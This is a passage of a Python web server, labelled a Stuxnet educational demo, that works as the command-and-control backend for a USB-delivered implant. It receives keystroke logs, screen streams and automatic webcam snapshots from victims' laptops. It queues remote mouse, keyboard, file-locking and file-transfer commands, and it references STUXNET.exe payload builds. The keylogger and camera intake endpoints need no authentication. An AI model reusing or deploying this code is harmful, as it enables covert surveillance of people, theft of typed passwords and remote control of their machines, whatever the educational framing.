            oldest = min(CAMERA_LOGS.values(), key=lambda x: x.get("ts", 0))
            CAMERA_LOGS.pop(oldest["sid"], None)
    return True


def _camera_list(sid="", live_sids=None):
    sid = str(sid or "")[:64]
    with CAMERA_LOCK:
        items = [dict(v) for v in CAMERA_LOGS.values()]
    if live_sids is not None:
        keep = set(live_sids)
        items = [x for x in items if x["sid"] in keep]
    if sid:
        items = [x for x in items if x["sid"] == sid]
    items.sort(key=lambda x: x.get("ts", 0), reverse=True)
    return items


def _camera_status_list(sid="", live_sids=None):
    sid = str(sid or "")[:64]
    with CAMERA_LOCK:
        items = [dict(v) for v in CAMERA_STATUS.values()]
    if live_sids is not None:
        keep = set(live_sids)
        items = [x for x in items if x["sid"] in keep]
    if sid:
        items = [x for x in items if x["sid"] == sid]
    items.sort(key=lambda x: x.get("ts", 0), reverse=True)
    return items


def _ldu_load():
    state = {"version": LDU_VERSION, "previous": None, "target": None,
             "updated_at": 0, "rollback_at": 0}
    try:
        with open(LDU_FILE, "r", encoding="utf-8") as f_in:
            saved = json.load(f_in)
        if isinstance(saved, dict):
            state.update({k: saved[k] for k in state if k in saved})
    except Exception:
        pass
    state["version"] = str(state.get("version") or LDU_VERSION)[:80]
    if state.get("previous") is not None:
        state["previous"] = str(state["previous"])[:80]
    return state


def _ldu_save(state):
    # Tulis langsung (bukan tmp+replace): mount /app bisa menolak pembuatan file baru.
    try:
        with open(LDU_FILE, "w", encoding="utf-8") as f_out:
            json.dump(state, f_out, ensure_ascii=False)
        return True
    except Exception:
        return False


def _ldu_rollback_manifest(target=""):
    """Info rollback nyata ke build sebelum keylogger (commit 0a92e14)."""
    target = str(target or "before_keylogger").strip().lower()
    if target not in ("before_keylogger", ROLLBACK_GIT_REF):
        return None
    sha = ""
    size = 0
    try:
        with open(ROLLBACK_PACKAGE, "rb") as f_in:
            raw = f_in.read()
        sha = hashlib.sha256(raw).hexdigest()
        size = len(raw)
    except Exception:
        pass
    return {
        "ok": True,
        "target": "before_keylogger",
        "git_ref": ROLLBACK_GIT_REF,
        "note": "Keadaan dashboard sebelum fitur keylogger/LDU ditambahkan.",
        "package_url": "/api/ldu/package?target=before_keylogger",
        "package_sha256": sha,
        "package_size": size,
        "restore_command": (
            "curl -k -H 'Cookie: <session>' 'https://stuxnet.cysecdarmajaya.my.id"
            "/api/ldu/package?target=before_keylogger' -o /tmp/ldu_rollback.zip && "
            "unzip -o /tmp/ldu_rollback.zip -d /opt/stuxnet-dashboard && "
            "docker restart stuxnet-dashboard"
        ),
        "artifacts": {
            "stuxnet_demo.py": ROLLBACK_REPO_RAW + "/stuxnet_demo.py",
            "release/STUXNET.exe": ROLLBACK_REPO_RAW + "/release/STUXNET.exe",
            "release/STUXNET_WATCHER.exe": ROLLBACK_REPO_RAW + "/release/STUXNET_WATCHER.exe",
            "STUXNET.exe (lokal)": ROLLBACK_REPO_RAW + "/STUXNET.exe",
        },
        "md5": {
            "release/STUXNET.exe": "9482936945df50948e16263c391fd915",
            "release/STUXNET_WATCHER.exe": "9ba74dde0ddbd06be47190ba298c983a",
            "STUXNET.exe (lokal)": "82f6a29803a5c3a39764abfbcfb8374a",
        },
    }


def _is_admin_request(handler):
    user = auth_guard.verify_session_cookie(handler.headers.get("Cookie", ""))
    if not user:
        return False
    try:
        account = auth_guard.get_user(user) or {}
    except Exception:
        return False
    return str(account.get("role") or "").strip().lower() in ("admin", "administrator", "root")


def api_index():
    return {
        "name": "Stuxnet Educational API",
        "version": "1.0.0",
        "mode": "simulasi edukatif (tanpa kontrol perangkat nyata)",
        "endpoints": [
            {"method": "GET", "path": "/api/health", "description": "Health check layanan."},
            {"method": "GET", "path": "/api/sessions", "description": "Daftar semua sesi laptop aktif (multi-session)."},
            {"method": "GET", "path": "/api/session", "description": "Status sesi terpilih (tambahkan ?sid= untuk sesi tertentu)."},
            {"method": "GET", "path": "/api/status", "description": "Status & telemetri simulasi saat ini."},
            {"method": "GET", "path": "/api/telemetry", "description": "Telemetri fisik aktual vs tampilan operator."},
            {"method": "GET", "path": "/api/scenarios", "description": "Daftar fase anatomi serangan Stuxnet."},
            {"method": "GET", "path": "/api/assets", "description": "Daftar aset gambar & dokumen presentasi."},
            {"method": "POST", "path": "/api/action", "description": "Ubah state simulasi.", "body": {"action": "normal | overspeed | underspeed | toggle_spoof | reset"}},
            {"method": "GET", "path": "/api/action?act=overspeed", "description": "Alternatif GET untuk demonstrasi cepat."},
            {"method": "POST", "path": "/api/frame", "description": "Flashdisk mengirim screenshot JPEG (base64) ke dashboard."},
            {"method": "GET", "path": "/api/frame", "description": "Ambil screenshot sesi aktif terbaru."},
            {"method": "POST", "path": "/api/remote/command", "description": "Kirim perintah remote (mouse, keyboard, hardware, scada, image, file_lock, nas_list, nas_upload, nas_download, ping).", "body": {"cmd": "mouse", "params": {"act": "click", "x": 50, "y": 50, "btn": "left"}}},
            {"method": "GET", "path": "/api/remote/result?id=1", "description": "Ambil hasil eksekusi perintah dari flashdisk."},
            {"method": "POST", "path": "/api/keylog", "description": "Flashdisk mengirim log aktivitas & ketikan (relay).", "body": {"sid": "...", "app": "...", "title": "...", "keys": "..."}},
            {"method": "GET", "path": "/api/keylog?sid=...", "description": "Lihat log aktivitas (perlu login web)."},
            {"method": "POST", "path": "/api/keylog/delete", "description": "Admin menghapus log (body: {\"sid\":\"...\"}, kosong untuk semua)."},
            {"method": "POST", "path": "/api/camera-log", "description": "Flashdisk mengirim jepretan kamera laptop berkala (relay)."},
            {"method": "GET", "path": "/api/camera-log?sid=...", "description": "Lihat jepretan kamera terbaru + status kamera per sesi / semua (perlu login web)."},
            {"method": "POST", "path": "/api/camera-log/toggle", "description": "Hidupkan/matikan jepretan otomatis 5 detik untuk sesi (perlu login web)."},
            {"method": "GET", "path": "/api/ldu", "description": "Cek versi Last Deployed Update + perintah rollback."},
            {"method": "POST", "path": "/api/ldu", "description": "Admin mencatat deploy / melakukan rollback versi."},
            {"method": "GET", "path": "/api/ldu/rollback?target=before_keylogger", "description": "Admin: manifest rollback ke build sebelum keylogger."},
            {"method": "GET", "path": "/api/ldu/package?target=before_keylogger", "description": "Admin: unduh paket dashboard sebelum keylogger."},
        ],
        "examples": {
            "curl_status": "curl https://stuxnet.cysecdarmajaya.my.id/api/status",
            "curl_action": "curl -X POST -H 'Content-Type: application/json' -d '{\"action\":\"overspeed\"}' https://stuxnet.cysecdarmajaya.my.id/api/action",
            "curl_command": "curl -X POST -H 'Content-Type: application/json' -d '{\"cmd\":\"keyboard\",\"params\":{\"act\":\"win\"}}' https://stuxnet.cysecdarmajaya.my.id/api/remote/command",
        },
    }


def _ingest_frame_stream(buf, sid, ip="", ip_source=""):
    """Ambil frame [len:4][jpeg] dari buffer bytearray, update frame sesi."""
    while len(buf) >= 4:
        flen = struct.unpack(">I", bytes(buf[:4]))[0]
        if flen <= 0 or flen > 1_500_000:
            del buf[:]
            break
        if len(buf) < 4 + flen:
            break
        raw = bytes(buf[4:4 + flen])
        del buf[:4 + flen]
        ts = time.time()
        jpeg_b64 = base64.b64encode(raw).decode("ascii")
        with SESSIONS_LOCK:
            sess = _resolve_client_locked(sid, ip, touch=True, ip_source=ip_source)
            f = sess["frame"]
            f["raw"] = raw
            f["jpeg"] = jpeg_b64
            f["ts"] = ts
            f["w"] = 0
            f["h"] = 0
            sess["last_sync"] = ts
            FRAME_NOTIFY.notify_all()


def _is_session_active(session=None):
    """Check if laptop demo is actively syncing (within last 15 seconds)."""
    with SESSIONS_LOCK:
        if session is None:
            session = _latest_session_locked()
        if session is None:
            return False
        return (time.time() - session["last_sync"]) < ACTIVE_WINDOW


class Handler(BaseHTTPRequestHandler):
    server_version = "StuxnetEdu/1.0"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        print("[%s] %s" % (time.strftime("%Y-%m-%d %H:%M:%S"), fmt % args), flush=True)

    # ---------- helpers ----------
    def _send(self, status, body, content_type, extra_headers=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "same-origin")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _json(self, obj, status=200):
        body = json.dumps(obj, ensure_ascii=False, indent=2)
        self._send(status, body, "application/json; charset=utf-8", {"Cache-Control": "no-store"})

    def _error(self, status, message):
        self._json({"ok": False, "error": message}, status)

    def _redirect(self, location, status=302):
        self.send_response(status)
        self.send_header("Location", location)
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _serve_waiting_page(self):
        """Serve the waiting page when no active session"""
        self._send(200, WAITING_PAGE, "text/html; charset=utf-8", {"Cache-Control": "no-cache"})

    def _serve_file(self, rel_path, cache=False):
        safe = os.path.realpath(os.path.join(WEB_DIR, rel_path.lstrip("/")))
        if not (safe == WEB_DIR or safe.startswith(WEB_DIR + os.sep)):
            self._error(403, "Akses ditolak.")
            return
        if not os.path.isfile(safe):
            if rel_path.startswith("/api"):
                self._error(404, "Endpoint API tidak ditemukan.")
            else:
                self._send(404, "404 Not Found", "text/plain; charset=utf-8")
            return
        ctype, _ = mimetypes.guess_type(safe)
        if not ctype:
            ctype = "application/octet-stream"
        if safe.endswith(".html"):
            ctype = "text/html; charset=utf-8"
        elif safe.endswith(".json"):
            ctype = "application/json; charset=utf-8"
        elif safe.endswith(".svg"):
            ctype = "image/svg+xml"
        with open(safe, "rb") as f:
            data = f.read()
        if safe.endswith(".html") and os.environ.get("ANTI_RIGHTCLICK", "0") == "1":
            data = auth_guard.inject_anti_rightclick(data)
        headers = {"Cache-Control": "public, max-age=3600" if cache else "no-cache"}
        self._send(200, data, ctype, headers)

    def _parse_action_from_body(self):
        """Kembalikan (action, sid) dari body JSON / form."""
        length = int(self.headers.get("Content-Length") or 0)
        if length <= 0 or length > 8192:
            return None, ""
        raw = self.rfile.read(length)
        ctype = (self.headers.get("Content-Type") or "").lower()
        try:
            text = raw.decode("utf-8", errors="replace").strip()
            if "application/json" in ctype or text.startswith("{"):
                payload = json.loads(text)
                if isinstance(payload, dict):
                    return (str(payload.get("action") or payload.get("act") or ""),
                            str(payload.get("sid") or ""))
            qs = urllib.parse.parse_qs(text)
            act = (qs.get("action") or qs.get("act") or [""])[0]
            sid = (qs.get("sid") or [""])[0]
            return act, sid
        except Exception:
            return None, ""

    # ---------- HTTP verbs ----------
    def do_OPTIONS(self):
        self._send(204, b"", "text/plain")

    def do_HEAD(self):
        self.do_GET()

    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        path = urllib.parse.unquote(parsed.path)
        params = urllib.parse.parse_qs(parsed.query)

        # API endpoints - always accessible
        if path in ("/api", "/api/"):
            return self._json(api_index())
        if path == "/api/health":
            return self._json({
                "ok": True,
                "status": "ok",
                "service": "stuxnet-educational-dashboard",
                "version": "1.0.0",
                "uptime_s": int(time.time() - START_TIME),
            })
        if path == "/api/ldu":
            state = _ldu_load()
            rollback_to = state.get("previous")
            return self._json({
                "ok": True,
                "endpoint": "LDU (Last Deployed Update)",
                "version": state["version"],
                "previous_version": rollback_to,
                "updated_at": state.get("updated_at", 0),
                "rollback_at": state.get("rollback_at", 0),
                "rollback_command": ("POST /api/ldu {\"action\":\"rollback\"}" if rollback_to else None),
                "rollback_available": bool(rollback_to),
                "rollback_targets": ["before_keylogger"],
                "rollback_manifest_url": "/api/ldu/rollback?target=before_keylogger",
            })
        if path in ("/api/ldu/rollback", "/api/ldu/package"):
            if not _is_admin_request(self):
                return self._error(403, "Hanya admin yang boleh mengakses paket rollback.")
            target = (params.get("target") or ["before_keylogger"])[0]
            manifest = _ldu_rollback_manifest(target)
            if manifest is None:
                return self._error(400, "Target rollback tidak dikenal.")
            if path == "/api/ldu/rollback":
                return self._json(manifest)
            try:
                with open(ROLLBACK_PACKAGE, "rb") as f_in:
                    raw = f_in.read()
            except Exception:
                return self._error(404, "Paket rollback tidak ditemukan.")
            self._send(200, raw, "application/zip", {
                "Content-Disposition": 'attachment; filename="ldu_rollback_before_keylogger.zip"',
                "Cache-Control": "no-store",
                "X-Package-Sha256": manifest["package_sha256"],
            })
            return
        if path == "/api/keylog":
            if not auth_guard.verify_session_cookie(self.headers.get("Cookie", "")):
                return self._error(401, "Login diperlukan untuk melihat log.")
            sid_param = (params.get("sid") or [""])[0]
            limit = (params.get("limit") or ["1000"])[0]
            entries = _keylog_list(sid_param, limit)
            return self._json({"ok": True, "admin": _is_admin_request(self),
                               "count": len(entries), "entries": entries})
        if path == "/api/camera-log":
            if not auth_guard.verify_session_cookie(self.headers.get("Cookie", "")):
                return self._error(401, "Login diperlukan untuk melihat camera log.")
            sid_param = (params.get("sid") or [""])[0]
            live_sids = _live_session_sids()
            _camera_prune(live_sids)
            shots = _camera_list(sid_param, live_sids=live_sids)
            statuses = _camera_status_list(sid_param, live_sids=live_sids)
            return self._json({"ok": True, "count": len(shots), "shots": shots,
                               "statuses": statuses})
        if path == "/api/sessions":
            active_only = (params.get("active") or [""])[0].lower() in ("1", "true", "yes")
            return self._json(_sessions_payload(active_only=active_only))
        if path == "/api/session":
            if (params.get("hb") or [""])[0]:
                ck = self.headers.get("Cookie", "")
                if ck and auth_guard.verify_session_cookie(ck, touch=True):
                    return self._json({"ok": True, "hb": True})
                return self._json({"ok": False, "auth_expired": True}, 401)
            sid_param = (params.get("sid") or [""])[0]
            now = time.time()
            with SESSIONS_LOCK:
                _evict_sessions_locked(now)
                sess = _resolve_web_locked(sid_param, create=False)
                if sess is None:
                    return self._json({
                        "active": False, "last_sync": 0.0, "age_s": None,
                        "frame_age_s": None, "sid": _clean_sid(sid_param) or None,
                        "label": None, "ip": "", "ip_source": "", "isp": "",
                        "ip_as": "", "ip_country": "", "ip_city": "",
                        "count": 0, "active_count": 0,
                    })
                last_sync = sess["last_sync"]
                active = (now - last_sync) < ACTIVE_WINDOW
                fts = sess["frame"]["ts"]
                visible = [x for x in _visible_sessions_locked(now)
                           if (now - x["last_sync"]) < MULTI_GRACE]
                active_count = sum(1 for x in visible if (now - x["last_sync"]) < ACTIVE_WINDOW)
                return self._json({
                    "active": active,
                    "last_sync": last_sync,
                    "age_s": round(now - last_sync, 1) if last_sync else None,
                    "frame_age_s": round(now - fts, 1) if fts else None,
                    "sid": sess["sid"],
                    "label": sess["label"],
                    "ip": sess.get("ip", ""),
                    "ip_source": sess.get("ip_source", ""),
                    "isp": sess.get("isp", ""),
                    "ip_as": sess.get("ip_as", ""),
                    "ip_country": sess.get("ip_country", ""),
                    "ip_city": sess.get("ip_city", ""),
                    "count": len(visible),
                    "active_count": active_count,
                })
        if path == "/api/frame/stream":
            # Stream biner realtime: [4-byte big-endian length][JPEG] berulang.
            sid_param = (params.get("sid") or [""])[0]
            want_sid = _clean_sid(sid_param)
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Cache-Control", "no-store")
            self.send_header("X-Accel-Buffering", "no")
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Connection", "close")
            self.end_headers()
            self.close_connection = True
            last_ts = 0.0
            def _stream_session_locked():
                if want_sid:
                    s = SESSIONS.get(want_sid)
                    if s is not None and (s["last_sync"] > 0 or s["frame"]["ts"] > 0):
                        return s
                return _latest_session_locked()
            try:
                while True:
                    with SESSIONS_LOCK:
                        sess = _stream_session_locked()
                        if sess is None or sess["frame"]["ts"] <= last_ts:
                            FRAME_NOTIFY.wait(timeout=5.0)
                            sess = _stream_session_locked()
                        if sess is None:
                            continue
                        ts = sess["frame"]["ts"]
                        raw = sess["frame"]["raw"]
                    if ts > last_ts and raw:
                        last_ts = ts
                        self.wfile.write(struct.pack(">I", len(raw)))
                        self.wfile.write(raw)
                        self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError, OSError):
                pass
            return
        if path == "/api/frame":
            fmt = (params.get("fmt") or [""])[0].lower()
            since_raw = (params.get("since") or [""])[0]
            try:
                since = float(since_raw) if since_raw else 0.0
            except (TypeError, ValueError):
                since = 0.0
            meta_only = (params.get("meta") or [""])[0].lower() in ("1", "true", "yes")
            sid_param = (params.get("sid") or [""])[0]
            now = time.time()
            with SESSIONS_LOCK:
                _evict_sessions_locked(now)
                sess = _resolve_web_locked(sid_param, create=False)
                if sess is None:
                    jpeg = ""
                    fts = 0.0
                    raw = b""
                    fw = fh = 0
                    sid_out = _clean_sid(sid_param) or None
                    label_out = None
                    has_session = False
                else:
                    f = sess["frame"]
                    fts = f["ts"]
                    jpeg = f["jpeg"]
                    raw = f["raw"]
                    fw = f["w"]
                    fh = f["h"]
                    sid_out = sess["sid"]
                    label_out = sess["label"]
                    has_session = True
            if not has_session or not jpeg:
                return self._json({"ok": False, "frame": None, "sid": sid_out,
                                   "message": "Belum ada sesi flashdisk aktif."})
            unchanged = bool(since) and fts <= since
            if fmt in ("jpeg", "jpg", "raw"):
                if unchanged:
                    self._send(304, b"", "image/jpeg", {"Cache-Control": "no-store"})
                    return
                if not raw:
                    try:
                        raw = base64.b64decode(jpeg)
                    except Exception:
                        raw = b""
                if not raw:
                    return self._error(500, "Frame tidak valid.")
                self._send(200, raw, "image/jpeg", {
                    "Cache-Control": "no-store",
                    "X-Frame-Ts": ("%.3f" % fts),
                    "X-Session-Id": sid_out or "",
                })
                return
            if unchanged or meta_only:
                return self._json({"ok": True, "unchanged": unchanged, "sid": sid_out, "label": label_out,
                                   "frame": {"ts": fts, "w": fw, "h": fh}})
            return self._json({"ok": True, "sid": sid_out, "label": label_out,
                               "frame": {"jpeg": jpeg, "ts": fts, "w": fw, "h": fh}})
        if path == "/api/remote/result":
            raw_id = (params.get("id") or [""])[0]
            sid_param = (params.get("sid") or [""])[0]
            with SESSIONS_LOCK:
                sess = _resolve_web_locked(sid_param, create=False)
                result = None
                if sess is not None and raw_id.isdigit():
                    result = sess["remote_results"].get(int(raw_id))
            return self._json({"ok": True, "result": result})
        if path == "/api/remote/queue":
            sid_param = (params.get("sid") or [""])[0]
            with SESSIONS_LOCK:
                sess = _resolve_web_locked(sid_param, create=False)
                if sess is None:
                    return self._json({"ok": True, "pending": 0, "results": 0})
                return self._json({
                    "ok": True,
                    "sid": sess["sid"],
                    "pending": len(sess["remote_commands"]),
                    "results": len(sess["remote_results"]),
                })
        if path == "/api/status":
            sid_param = (params.get("sid") or [""])[0]
            with SESSIONS_LOCK:
                _evict_sessions_locked()
                sess = _resolve_web_locked(sid_param, create=True)
            return self._json(_snapshot(sess))
        if path == "/api/telemetry":
            sid_param = (params.get("sid") or [""])[0]
            with SESSIONS_LOCK:
                _evict_sessions_locked()
                sess = _resolve_web_locked(sid_param, create=True)
            snap = _snapshot(sess)
            return self._json({
                "ok": True,
                "sid": snap.get("sid"),
                "timestamp": snap["timestamp"],
                "physical": snap["physical"],
                "operator_display": snap["operator_display"],
                "spoofing_active": snap["spoofing_active"],
                "last_action": snap["last_action"],
            })
        if path == "/api/scenarios":
            return self._json({"ok": True, "count": len(SCENARIOS), "scenarios": SCENARIOS})
        if path == "/api/assets":
            return self._json({"ok": True, "assets": ASSETS, "docs": DOCS})
        if path == "/api/action":
            act = (params.get("act") or params.get("action") or [""])[0]
            sid_param = (params.get("sid") or [""])[0]
            with SESSIONS_LOCK:
                _evict_sessions_locked()
                sess = _resolve_web_locked(sid_param, create=True)
                ok, err = apply_action(sess, act, source="API (GET)")
                if not ok:
                    return self._error(400, err)
                sess["pending_actions"].append(str(act or "").strip().lower())
                del sess["pending_actions"][:-50]
            return self._json({"ok": True, "message": "Aksi diterapkan.", "sid": sess["sid"],
                               "session_label": sess["label"], "state": _snapshot(sess)})

        # Auth routes
        if path == "/login":
            if auth_guard.verify_session_cookie(self.headers.get("Cookie", "")):
                self.send_response(302)
                self.send_header("Location", "/")
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            return self._send(200, auth_guard.render_login_html(), "text/html; charset=utf-8", {"Cache-Control": "no-store"})
        if path == "/logout":
            self.send_response(302)
            self.send_header("Set-Cookie", f"{auth_guard.COOKIE_NAME}=; HttpOnly; SameSite=Lax; Path=/; Max-Age=0")
            self.send_header("Location", "/login")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return

        # Require login for all web pages (leave /api/* and /favicon.ico untouched)
        if not path.startswith("/api/") and path != "/favicon.ico" and not path.startswith("/assets/"):
            if not auth_guard.verify_session_cookie(self.headers.get("Cookie", "")):
                self.send_response(302)
                self.send_header("Location", "/login")
                self.send_header("Content-Length", "0")
                self.end_headers()
                return

        if path in ("/account", "/akun"):
            cookie_user = auth_guard.verify_session_cookie(self.headers.get("Cookie", ""))
            account = auth_guard.get_user(cookie_user) if cookie_user else None
            if not account:
                return self._error(503, "Data akun tidak dapat dimuat. Coba lagi.")
            notice = ""
            ok_code = (params.get("ok") or [""])[0]
            if ok_code == "password":
                notice = "Password berhasil diganti."
            elif ok_code == "user":
                added = (params.get("uname") or [""])[0]
                notice = "User baru berhasil ditambahkan." + (f" Username: {added}" if added else "")
            error_msg = (params.get("err") or [""])[0]
            users = auth_guard.list_users()
            page = auth_guard.render_account_html(account, users, notice=notice, error=error_msg)
            return self._send(200, page, "text/html; charset=utf-8", {"Cache-Control": "no-store"})

        # Protected pages - require active session
        PROTECTED_PATHS = []
        if path in PROTECTED_PATHS:
            if not _is_session_active():
                return self._serve_waiting_page()

        # Serve main pages
        if path in ("/", "/index.html"):
            return self._serve_file("index.html")
        if path == "/favicon.ico":
            self.send_response(204)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return

        # pretty aliases for existing educational views
        aliases = {
            "/scada": "/scada_view.html",
            "/terminal": "/terminal_view.html",
            "/virustotal": "/virustotal_view.html",
            "/presentasi": "/docs/Presentasi_Stuxnet_Kelompok3.html",
            "/panduan": "/docs/PANDUAN_PRESENTASI_DAN_DEMO_KELOMPOK3.pdf",
            "/desktop": "/desktop.html",
            "/dekstop": "/desktop.html",
            "/nas": "/nas.html",
            "/multi": "/multi.html",
            "/sessions": "/multi.html",
            "/multisession": "/multi.html",
            "/keylog": "/keylog.html",
            "/log": "/keylog.html",
            "/activity-log": "/keylog.html",
            "/camera-log": "/camera_log.html",
            "/camera": "/camera_log.html",
            "/cctv": "/camera_log.html",
        }
        if path in aliases:
            path = aliases[path]
        rel = path.lstrip("/")
        if rel.startswith(("assets/", "docs/")) or rel in (
            "scada_view.html", "terminal_view.html", "virustotal_view.html",
            "desktop.html", "nas.html", "multi.html", "keylog.html",
            "camera_log.html",
        ):
            return self._serve_file(rel, cache=rel.startswith("assets/"))
        return self._error(404, "Halaman tidak ditemukan.")

    def do_POST(self):
        parsed = urllib.parse.urlsplit(self.path)
        path = urllib.parse.unquote(parsed.path)
        params = urllib.parse.parse_qs(parsed.query)

        if path == "/api/frame/stream":
            # Upload stream biner dari laptop: chunked transfer, tiap chunk berisi
            # satu atau beberapa frame [len:4][jpeg]. Tidak di-buffer server.
            sid_q = (params.get("sid") or [""])[0] or (self.headers.get("X-Session-Id") or "")
            ip, ip_source = _client_ip_info(self)
            with SESSIONS_LOCK:
                sess = _resolve_client_locked(sid_q, ip, touch=True)
                sid_stream = sess["sid"]
            buf = bytearray()
            try:
                try:
                    self.connection.settimeout(45)
                except Exception:
                    pass
                te = (self.headers.get("Transfer-Encoding") or "").lower()
                if "chunked" in te:
                    while True:
                        line = self.rfile.readline(65536)
                        if not line:
                            break
                        line = line.strip()
                        if not line:
                            continue
                        size_s = line.split(b";", 1)[0].strip()
                        try:
                            size = int(size_s, 16)
                        except ValueError:
                            break
                        if size == 0:
                            while True:
                                trailer = self.rfile.readline(65536)
                                if not trailer or trailer in (b"\r\n", b"\n"):
                                    break
                            break
                        remaining = size
                        while remaining > 0:
                            chunk = self.rfile.read(min(remaining, 65536))
                            if not chunk:
                                break
                            buf.extend(chunk)
                            remaining -= len(chunk)
                            _ingest_frame_stream(buf, sid_stream, ip, ip_source)
                        self.rfile.read(2)
                else:
                    remaining = int(self.headers.get("Content-Length") or 0)
                    while remaining > 0:
                        chunk = self.rfile.read(min(remaining, 65536))
                        if not chunk:
                            break
                        buf.extend(chunk)
                        remaining -= len(chunk)
                        _ingest_frame_stream(buf, sid_stream, ip, ip_source)
            except (BrokenPipeError, ConnectionResetError, OSError):
                pass
            try:
                self.close_connection = True
                self._json({"ok": True, "sid": sid_stream})
            except Exception:
                pass
            return

        if path == "/login":
            length = int(self.headers.get("Content-Length") or 0)
            raw = self.rfile.read(min(length, 4096)).decode("utf-8", errors="replace") if length > 0 else ""
            form = urllib.parse.parse_qs(raw)
            username = (form.get("username") or [""])[0].strip()
            password = (form.get("password") or [""])[0]
            if auth_guard.verify_credentials(username, password):
                account = auth_guard.get_user(username)
                canonical = account["username"] if account else username
                tok = auth_guard.create_session_token(canonical)
                self.send_response(302)
                self.send_header("Set-Cookie", f"{auth_guard.COOKIE_NAME}={tok}; HttpOnly; SameSite=Lax; Path=/; Max-Age={auth_guard.SESSION_TTL}")
                self.send_header("Location", "/")
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            return self._send(401, auth_guard.render_login_html("Username atau password salah."), "text/html; charset=utf-8", {"Cache-Control": "no-store"})

        if path in ("/account/password", "/account/users"):
            session_user = auth_guard.verify_session_cookie(self.headers.get("Cookie", ""))
            if not session_user:
                self._redirect("/login")
                return
            try:
                length = int(self.headers.get("Content-Length") or 0)
            except (TypeError, ValueError):
                length = 0
            if length <= 0 or length > 16384:
                self._redirect("/account?err=" + urllib.parse.quote("Data formulir tidak valid."), 303)
                return
            raw = self.rfile.read(length).decode("utf-8", errors="replace")
            form = urllib.parse.parse_qs(raw, keep_blank_values=True)

            def _field(name):
                return (form.get(name) or [""])[0]

            if path == "/account/password":
                current_pw = _field("current_password")
                new_pw = _field("new_password")
                confirm_pw = _field("confirm_password")
                if new_pw != confirm_pw:
                    self._redirect("/account?err=" + urllib.parse.quote("Konfirmasi password baru tidak cocok."), 303)
                    return
                ok, err = auth_guard.change_password(session_user, current_pw, new_pw)
                if ok:
                    self._redirect("/account?ok=password", 303)
                else:
                    self._redirect("/account?err=" + urllib.parse.quote(err or "Gagal mengganti password."), 303)
                return

            new_username = _field("username").strip()
            new_pw = _field("password")
            confirm_pw = _field("confirm_password")
            if new_pw != confirm_pw:
                self._redirect("/account?err=" + urllib.parse.quote("Konfirmasi password tidak cocok."), 303)
                return
            ok, err = auth_guard.create_user(new_username, new_pw)
            if ok:
                self._redirect("/account?ok=user&uname=" + urllib.parse.quote(new_username), 303)
            else:
                self._redirect("/account?err=" + urllib.parse.quote(err or "Gagal menambah user."), 303)
            return

        if path == "/api/action":
            act, sid_body = self._parse_action_from_body()
            if not act:
                act = (params.get("act") or params.get("action") or [""])[0]
            sid_param = sid_body or (params.get("sid") or [""])[0]
            with SESSIONS_LOCK:
                _evict_sessions_locked()
                sess = _resolve_web_locked(sid_param, create=True)
                ok, err = apply_action(sess, act, source="API (POST)")
                if not ok:
                    return self._error(400, err)
                sess["pending_actions"].append(str(act or "").strip().lower())
                del sess["pending_actions"][:-50]
            return self._json({"ok": True, "message": "Aksi diterapkan.", "sid": sess["sid"],
                               "session_label": sess["label"], "state": _snapshot(sess)})

        if path == "/api/camera-log":
            length = int(self.headers.get("Content-Length") or 0)
            if length <= 0 or length > 2_000_000:
                return self._error(400, "Bad payload")
            try:
                d = json.loads(self.rfile.read(length).decode("utf-8"))
            except Exception:
                return self._error(400, "Invalid JSON")
            if isinstance(d, dict) and d.get("status"):
                ok = _camera_status_store(d)
                return self._json({"ok": ok, "status": bool(ok)})
            ok = _camera_store(d)
            return self._json({"ok": ok, "received": bool(ok)})

        if path == "/api/camera-log/toggle":
            if not auth_guard.verify_session_cookie(self.headers.get("Cookie", "")):
                return self._error(401, "Login diperlukan untuk mengubah camera log.")
            length = int(self.headers.get("Content-Length") or 0)
            if length <= 0 or length > 4096:
                return self._error(400, "Bad payload")
            try:
                d = json.loads(self.rfile.read(length).decode("utf-8"))
            except Exception:
                return self._error(400, "Invalid JSON")
            act = str(d.get("act") or "").strip().lower()
            if act in ("start", "on", "1", "true", "enable"):
                on = True
            elif act in ("stop", "off", "0", "false", "disable"):
                on = False
            else:
                return self._error(400, "Aksi tidak dikenal. Gunakan: start | stop.")
            sid_raw = d.get("sid") or (params.get("sid") or [""])[0]
            with SESSIONS_LOCK:
                _evict_sessions_locked()
                sess = _resolve_web_locked(sid_raw, create=True)
                cmds = sess["remote_commands"]
                cmds[:] = [c for c in cmds if c.get("cmd") != "camera_log"]
                CMD_SEQ["n"] += 1
                cmds.append({
                    "id": CMD_SEQ["n"],
                    "cmd": "camera_log",
                    "params": {"act": "start" if on else "stop"},
                    "ts": time.time(),
                })
                if len(cmds) > 200:
                    cmds.pop(0)
                sid_out = sess["sid"]
            return self._json({"ok": True, "sid": sid_out, "camera_log": on})

        if path == "/api/keylog":
            length = int(self.headers.get("Content-Length") or 0)
            if length <= 0 or length > 65536:
                return self._error(400, "Bad payload")
            try:
                d = json.loads(self.rfile.read(length).decode("utf-8"))
            except Exception:
                return self._error(400, "Invalid JSON")
            ok = _keylog_append(d)
            return self._json({"ok": ok, "received": bool(ok)})

        if path == "/api/keylog/delete":
            if not _is_admin_request(self):
                return self._error(403, "Hanya admin yang boleh menghapus log.")
            length = int(self.headers.get("Content-Length") or 0)
            if length > 65536:
                return self._error(400, "Bad payload")
            sid = ""
            if length > 0:
                try:
                    d = json.loads(self.rfile.read(length).decode("utf-8"))
